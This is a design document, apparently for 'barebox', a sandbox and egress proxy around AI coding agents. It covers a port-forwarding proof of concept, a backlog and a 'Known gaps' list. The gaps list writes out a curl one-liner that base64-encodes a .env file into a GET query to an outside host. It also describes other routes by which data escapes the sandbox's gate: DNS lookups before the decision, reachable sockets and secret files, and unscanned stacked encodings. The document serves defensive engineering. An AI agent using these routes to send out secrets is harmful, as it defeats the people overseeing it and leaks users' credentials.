POC (Dec 7, scratchpad m20poc, bwrap 0.12.0, socat 1.8.1.3, Node 22.22): GO. The forward works (body marker, both options); no new way out (inside to a host-only listener and to 1.1.1.1 both exit 7, same as with no forward; `--share-net` shows the check can fail); start cost 0.3-0.4 ms (median of 10, quiet machine: 7.0 ms none, 7.4 ms B); a WebSocket passes; nothing listening inside gives the browser exit 52 (empty reply) at once; after a normal end and a stop no host listener or socat is left; after SIGKILL of `sbx` the box dies (die-with-parent) and only the socket file stays until the runtime sweep, as agent.sock does today. Host-side connections must be async (a sync client in the same process deadlocks). socat: `ACCEPT-FD` is new in socat 1.8.0.0 (its CHANGES file, `V 1.8.0.0`; `shut-down` since 1.7.1.0). Ubuntu 24.04 ships 1.8.0.0 and 26.04 ships 1.8.1.1 (launchpad, Dec 7), so CI has it; older distros (socat 1.7.x) do not. Only `--port` needs it: without it, `--port` should exit 2 before the box starts, naming the socat version needed (as `--overlay` does for bwrap 0.11), and runs without `--port` are unchanged. The CI run is the proof on 1.8.0.0.

Round 2 (Dec 7, user: "recs"):

8. socat older than 1.8.0 with `--port`: exit 2 before the box starts, `--port needs socat 1.8.0 or newer (this machine has X)`; runs without `--port` are unchanged.
9. Start line per port, printed only once the host port is open: `port 3000: http://127.0.0.1:3000 (the page runs in your browser, outside the box)`; when it moved, `port 3000: http://127.0.0.1:3001 (3000 was busy; the page runs in your browser, outside the box)`.
10. `--json`: one event per port at the start, `{"ev":"port","box":3000,"host":3001,"url":"http://127.0.0.1:3001"}`; nothing per connection.
11. Audit: one note per port at the start (box and host port); nothing per connection (opening the page is the user's act, not the agent's).
12. Tests that can fail: the page reaches the server; the agent reaches nothing new; next free port; ten busy ports exit 2; old socat exit 2; a WebSocket passes; nothing listening is left after a normal end, a stop and a SIGKILL; the private Node fd line is pinned by its own test.

POC (module 0): the riskiest assumption is that a host-to-box forward works through bwrap's network namespace with the existing socat pattern, opens no new outbound path, costs no measurable start time, and leaves no listener behind after the run, SIGKILL included.


### Not sorted

Ideas with no order and no decision yet.

| Item | Note |
|---|---|
| macOS walls | `sandbox-exec` profile plus APFS clone (`cp -c`) for undo. No Mac available; needs a test machine (borrowed Mac or macOS CI runner). About 1-1.5 days. |
| Body placeholder swap | For cards, for example `{{CARD}}` in a form body. |
| Per-step snapshots | Per-step undo of the upper layer. |
| Undo by default, cheaply | A start baseline of sizes and times instead of reading every file (M19 measured +1.2 s per run with the full read); measure on a big repo before deciding (Dec 6, user). |
| Phone push approvals | A web or chat page for asks as well as the terminal (trueforge answers tool approvals in its chat UI, Dec 7). Same one ask channel (asks/ -> answers/). |
| Landlock / seccomp hardening | |
| GraphQL / gRPC parsing | |
| Llama end-of-run summary | Plain-language summary of the diff and audit log, flags off-task changes; model output treated as untrusted. Optional. |
| Go proxy rewrite | Verdict below. |
| Windows (WSL2) | Not pursued (Dec 6, user): no Windows to test on. |
| `multipart/form-data` text fields | In the M10 body view, for the Mailgun recipient in the M11 question (optional backlog, Nov 11). |
| `br` and zstd body decoding | Only if a real client needs it; the decoder window (up to 16 MB, sender-chosen) needs its own bench (optional backlog, Nov 11). |
| Runs under an agent harness | Position barebox as the box around a harness, not a rival: an agent built on a harness such as trueforge runs inside `sbx run` like Claude Code does. Its approvals cover tool calls; barebox covers what actually leaves the machine. One README line; a real run under a harness before claiming it (Dec 7). |
| Published benchmarks | A short page with the bench method and numbers (start time, proxy memory at 10-40 agents), as harness projects publish (Dec 7). The memory gate change (median of 3, peak heap) lands first. |

**Reference, Dec 7: trueforge** (github.com/truefoundry/trueforge; README read only, docs pages not read). An open-source agent harness (MIT, TypeScript, Node >=22.14): it runs the agent loop, tools, skills and sessions, with a chat UI, HTTP API and SDKs; local with SQLite, hosted with Postgres, Redis, Docker/Helm. Sandboxing is one tool the agent calls, on Daytona (a remote service); approvals are for tool calls and ask-the-user questions in its chat. The README does not mention egress control, secret swapping, file undo, resource limits or a request audit. A different layer from barebox: it could run inside `sbx run`.

**Go verdict, verbatim** (docs/archive/agent-sandbox-prd.md:798-800):

> Verdict: Node, with no real contest. Go wins on memory and shipping. Node wins on reuse, and that reuse turns out to be large. Go could come back later as a rewrite of just the proxy, if measurements ever show memory is the bottleneck.

## 10. Known gaps

- **Writes over sockets escape the overlay.** A local Postgres or Docker daemon is not a file (docs/archive/agent-sandbox-prd.md:804).
- **Commit conflicts.** If the user edits the same files during a run, the undo layer flags the conflict. It does not merge (docs/archive/agent-sandbox-prd.md:805).
- **Held requests can time out on the server side.** Holding happens before forwarding, so only the agent's client waits (docs/archive/agent-sandbox-prd.md:806).
- **Card numbers in bodies over 64 KB are not checked.** Such bodies stream through with the normal letter and mode decision. Checking and denying them would break large uploads, because random 16-digit ids pass Luhn about 1 time in 10 (docs/archive/agent-sandbox-prd.md:807).
- **`br` and `zstd` request bodies are not decoded; a card inside one is not found** (backlog, section 9 "Not sorted").
- **Stacked encodings (`gzip, gzip`, `gzip, br`) are not decoded; a card inside one is not found.** The body is scanned as sent, so only the compressed outer layer is checked, while the server decodes every layer. Only a deliberate sender stacks encodings (decided Nov 11: no decode, gzip and deflate only).
- **A gzip body with bytes after its member (trailing garbage) is not decoded by Node's zlib; it is scanned as sent, so a card inside the compressed member is not found.** Only a deliberate sender makes such a body.
- **Raw deflate sent as `deflate` is not decoded** (removed Nov 11 after it misread plain JSON). A body without the zlib header fails to decode and is scanned as sent, so a card inside a genuine raw-deflate body is not found. Only old or broken clients send raw deflate under that label.
- **API keys or passwords inside a body still appear in the 4 KB preview** (ask file only; the audit file holds no preview). Card numbers are masked. bareguard's redaction covers common token shapes once it lands. barebox builds no scrubber of its own (docs/archive/agent-sandbox-prd.md:808).
- **Gate decision lines keep the URL as sent (found Nov 30).** barebox's own audit lines (deny, hold, body and the like) mask userinfo and card numbers in `url`. bareguard's `gate`, `hold` and `approval` lines record the request URL unmasked. bareguard's `secrets.patterns` can't run a Luhn check, and it keeps a match's first 4 characters, so barebox can't apply its mask there. Closing this needs a function-redactor hook upstream (to be asked of the guard session), then a pin bump.
- **Payment domains are yours to list** (built Nov 29, M11). barebox ships no built-in payment or send domains: a fresh install asks only for the four path fragments and card numbers, and a request to a payment domain you did not list under `floor` is decided by its letter and the mode (docs/archive/agent-sandbox-prd.md:809).
- **Held bodies add up on disk while held.** Each body is deleted once it is sent or refused (checked Dec 6). Each agent has one parked body of up to 50 MB (`heldBodyMaxMB`) in `<runtime>/held`, so 40 agents can hold 2 GB; the runtime defaults to a temp dir, often a RAM-backed tmpfs. There is no total cap. The proxy memory budget (about 205-245 MB over HTTPS, set Nov 2, replacing 145-175 MB) does not count it (docs/archive/agent-sandbox-prd.md:810). Only this short peak is uncapped (decided Dec 6, M19: known gap, not built).
- **Certificate pinning breaks inspection.** Out of scope (docs/archive/agent-sandbox-prd.md:811).
- **Data in a GET leaves free in every mode (found Nov 3, reproduced).** `r` is free by design, but the URL carries data to any host that resolves: in `ask` mode, `curl "https://httpbin.org/anything/pixel.gif?d=$(base64 .env)"` delivered the file with 0 asks. Demo B's attacker host is `attacker.invalid`, refused only as unresolvable, so it never covered this. Options considered: ask on first contact with a new host per run; treat a large or high-entropy query as `x`; a free-read host list with the rest asking in `ask`. Decided Nov 3 (user): known limit for the hackathon release. Nov 5 (user): next after the floor work. The first-contact option needs the DNS fix below (docs/archive/agent-sandbox-prd.md:812). M14 closes this for hosts you never chose, in `ask` and `auto` (a first request to a new host asks, showing the capped URL, before any data leaves). It stays open for data sent to a host you allowed (`hosts.allow` or an answer) and for every host in `trust`.
- **DNS resolves before the gate (found Nov 3, code-verified, not observed on the wire).** `checkUpstream` resolves the hostname on arrival (in `handleRequest` for plain HTTP, in `handleConnect` at CONNECT), before the gate decides. Data encoded in a hostname reaches the attacker's name server even when the request is then held or denied, in every mode. Fix: decide first, resolve after; for CONNECT, resolve when the first request in the tunnel is decided. Decided Nov 3 (user): known limit for the hackathon release; the fix is planned after it (docs/archive/agent-sandbox-prd.md:813). M14 runs the host decision before `checkUpstream` at the plain-HTTP and CONNECT doors, so a name on `hosts.deny`, or on no list in `ask`/`auto`, is not resolved before a person decides; a tunnel to an unknown host opens with no DNS and asks on its first inner request. It stays open for hosts you allowed (resolved at once) and for `trust`, where unknown hosts pass and resolve.
- **Bulk data in a GET URL to a host you allowed is not checked (decided Nov 29, user).** The URL data check (old M15) is dropped: it only backed up M14 for hosts already allowed, and a guessed length threshold asks in every mode, `trust` included, so signed S3 links, OAuth redirects and page cursors would raise false asks. Docs say so; never claim it closed.
- **Model endpoints are open in `trust` (M12, Nov 30).** A built-in model call is free only with the run's own placeholder or a key you allowed in this run; any other key asks once in `ask` and `auto`. `trust` lets it through, `localLlm` servers are not checked, and a model API labelled `r` by a label goes out free with any key.
- **A model API labelled `r` is still card-scanned** (found Nov 3). Only the built-in endpoints and `localLlm` skip the card floor (`modelTools`). With a card number anywhere in the conversation, every later call to a labelled model API (Baseten in Demo A) is held (docs/archive/agent-sandbox-prd.md:815).
- **A Node install dir that contains the runtime shows `asks/` and other agents' sockets inside** (ledger, reproduced Nov 1). Rare layout. Fix: refuse such a runtime, or mask it under the Node bind (docs/archive/agent-sandbox-prd.md:816).
- **Better letters do not close these leaks.** A request classifier (rwxmap labels, or the rwxlite model in training) makes `r`/`w`/`x` more accurate per operation and can mark payment APIs. It cannot fix the leaks above: a GET carrying data is still a read, a model call is still `r`, and DNS order, the `~/.claude` mask and the Node bind are not about letters. Those need policy or proxy changes (docs/archive/agent-sandbox-prd.md:817).
- **No CPU, disk-space or network-speed limits.** M18 (Dec 2) caps memory, swap and processes per sandbox only; CPU was left out on purpose (an over-limit CPU only slows).
- **Every unnamed run leaves its runtime dir in /tmp (confirmed Dec 6).** About 188 KB per `sbx run`, mostly a copy of the CA bundle. M19 part A.
- **A dev server inside the sandbox cannot be opened from the host (confirmed Dec 6).** The sandbox has no network of its own. M20.
- **Limits and logout (M18, Dec 2).** On a host without linger (`loginctl show-user $USER -p Linger` = no), a sandbox left running in tmux after logout may be stopped with the user manager; untested. `loginctl enable-linger <user>` avoids it. Limits are per sandbox, so many busy sandboxes can still add up past the host's RAM.
- **Secret files not on the mask list, and unix sockets under $HOME or the project, are reachable (found Nov 30, risk map).** $HOME is bound read-only with about 20 credential paths masked; a project `.env` or `~/.config/<other>` reads fine, and a read-only bind does not stop connect(2) on a socket. Read-allowlist mounts were not taken (Risk-map follow-ups, Nov 30, in [Built modules M8-M18](../wiki/built-modules-m8-m18.md)).
- **The proxy sees traffic, not intent.** Every API needs a mapping. File edits and local stdio MCP servers never touch the network; the undo layer and locked paths cover files. An MCP server running outside the sandbox with its own credentials is a hole (docs/archive/agent-sandbox-prd.md:818).
